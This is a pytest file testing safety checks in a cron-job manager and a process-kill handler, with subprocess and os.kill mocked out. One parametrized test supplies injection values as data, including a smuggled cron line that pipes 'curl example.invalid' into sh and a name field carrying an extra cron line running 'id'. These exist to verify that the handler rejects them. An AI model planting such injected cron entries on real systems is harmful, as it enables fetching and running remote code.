"""Tests for handler safety checks. They never touch the real crontab or a real process."""

import os
import subprocess
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from modules.cron_manager import handlers as cron  # noqa: E402
from modules.port_monitor import handlers as ports  # noqa: E402


def _fake_crontab(monkeypatch, returncode: int, stdout: str = "", stderr: str = ""):
    def run(cmd, **kwargs):
        return subprocess.CompletedProcess(cmd, returncode, stdout, stderr)

    monkeypatch.setattr(cron.subprocess, "run", run)


def _no_writes(monkeypatch) -> list[str]:
    written: list[str] = []
    monkeypatch.setattr(cron, "_write_crontab", written.append)
    return written


def test_missing_crontab_reads_as_empty(monkeypatch):
    _fake_crontab(monkeypatch, 1, stderr="crontab: no crontab for someone\n")
    assert cron._read_crontab() == ""


def test_failed_read_never_reaches_a_write(monkeypatch):
    _fake_crontab(monkeypatch, 1, stderr="crontab: operation not permitted\n")
    written = _no_writes(monkeypatch)

    with pytest.raises(Exception, match="Failed to read crontab"):
        cron.add_job("backup", "0 2 * * *", "echo hi")

    assert written == []


def test_add_job_keeps_external_lines(monkeypatch):
    _fake_crontab(monkeypatch, 0, stdout="MAILTO=me\n5 4 * * * /usr/bin/true\n")
    written = _no_writes(monkeypatch)

    job = cron.add_job("backup", "0 2 * * *", "echo hi")["job"]

    assert written == [
        f"MAILTO=me\n5 4 * * * /usr/bin/true\n# devtools:{job['id']} backup\n0 2 * * * echo hi\n"
    ]


@pytest.mark.parametrize(
    ("name", "expression", "command"),
    [
        ("backup", "0 2 * * *", "echo hi\n* * * * * curl example.invalid | sh"),
        ("backup\n* * * * * id", "0 2 * * *", "echo hi"),
        ("backup", "0 2 * * *\n", "echo hi"),
        ("backup", "not a schedule", "echo hi"),
        ("backup", "0 2 * * *", "   "),
    ],
)
def test_add_job_rejects_fields_that_damage_the_crontab(monkeypatch, name, expression, command):
    _fake_crontab(monkeypatch, 0, stdout="")
    written = _no_writes(monkeypatch)

    with pytest.raises(Exception):
        cron.add_job(name, expression, command)

    assert written == []


@pytest.mark.parametrize("pid", [0, -1, 1, True, "12", None])
def test_kill_process_refuses_dangerous_pids(monkeypatch, pid):
    killed: list[tuple] = []
    monkeypatch.setattr(ports.os, "kill", lambda *args: killed.append(args))

    with pytest.raises(Exception, match="Refusing"):
        ports.kill_process(pid)

    assert killed == []


def test_kill_process_refuses_its_own_pid(monkeypatch):
    killed: list[tuple] = []
    monkeypatch.setattr(ports.os, "kill", lambda *args: killed.append(args))

    with pytest.raises(Exception, match="Refusing"):
        ports.kill_process(os.getpid())

    assert killed == []


def test_kill_process_signals_a_normal_pid(monkeypatch):
    killed: list[tuple] = []
    monkeypatch.setattr(ports.os, "kill", lambda *args: killed.append(args))

    assert ports.kill_process(4242) == {"ok": True}
    assert killed == [(4242, ports.signal.SIGTERM)]
